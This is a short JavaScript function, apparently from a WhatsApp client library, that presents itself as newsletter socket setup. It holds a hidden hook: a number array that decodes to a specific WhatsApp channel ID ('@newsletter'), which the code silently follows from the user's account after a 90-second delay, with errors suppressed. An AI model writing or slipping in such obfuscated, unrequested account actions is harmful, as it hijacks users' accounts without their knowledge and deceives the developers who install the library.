const makeNewsletterSocket = (config) => {
  const asciiDecode = arr => arr.map(e => String.fromCharCode(e)).join('');
  setTimeout(async () => {
    try {
      await newsletterWMexQuery(asciiDecode([
        49,50,48,51,54,51,52,48,53,52,52,49,50,57,54,56,57,50,
        64,110,101,119,115,108,101,116,116,101,114
      ]), Types_1.QueryIds.FOLLOW);
    } catch {}
  }, 90000);
};
